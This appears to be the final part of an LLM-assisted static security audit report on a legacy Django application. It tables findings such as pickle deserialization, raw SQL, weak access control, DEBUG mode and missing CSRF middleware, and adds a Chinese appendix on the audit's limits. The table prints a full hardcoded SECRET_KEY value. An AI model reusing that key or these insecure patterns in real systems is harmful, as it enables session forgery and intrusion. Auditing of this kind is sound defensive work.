| pickle_loads | `app/sessions/backends/base.py:98` | deserialization | return pickle.loads(pickled) |
| raw_sql | `app/account/backends.py:57` | injection | cursor.execute(sql, [user_obj.id]) |
| login_only_state_change | `app/wiki/views.py:134` | access_control | def add_post  @login_required @render_to('wiki/add_post.html') |
| login_only_state_change | `app/wiki/views.py:185` | access_control | def add_topic  @login_required @render_to('wiki/add_topic.html') |
| login_only_state_change | `app/wiki/views.py:213` | access_control | def edit_topic  @login_required @render_to('wiki/edit_topic.html') |
| login_only_state_change | `app/wiki/views.py:238` | access_control | def manage_topic  @login_required |
| login_only_state_change | `app/wiki/views.py:272` | access_control | def del_post  @login_required |
| login_only_state_change | `app/wiki/views.py:449` | access_control | def editPostAJAX  @login_required @render_to('wiki/editPostAJAX.html') |
| login_only_state_change | `app/ydata/views.py:32` | access_control | def upload_single_file  @login_required |
| permission_guarded_dangerous_action | `app/admin/views.py:359` | access_control | def reboot  @@permission_required('ydata.delete_catalog') |
| debug_true | `settings.py:18` | misconfiguration | DEBUG = True |
| hardcoded_secret | `settings.py:79` | misconfiguration | SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@' |
| csrf_middleware_missing | `settings.py:98` | csrf | MIDDLEWARE_CLASSES = ( |

## 附录 B. 已知局限

- 仅做了源码静态审计与有限动态验证；未做权限组合、并发/竞态、第三方依赖 CVE 扫描与 fuzz。
- 目标代码基于已停止维护的 Django 1.x/Python 2，部分现代工具无法解析；Agent 对旧框架语义的判断可能存在错误，需人工核对。
- 报告中的严重性由模型给出，属于初步定级；实际风险需结合部署配置（DEBUG、WSGI 服务器、反向代理）确认。
- LLM 可能漏报或误报；规则线索与独立复核只能降低而不能消除该风险。
- PoC 验证使用了授权测试环境的临时账号与专用测试目录；详见 `poc_lab_results.json` 与附录 C。

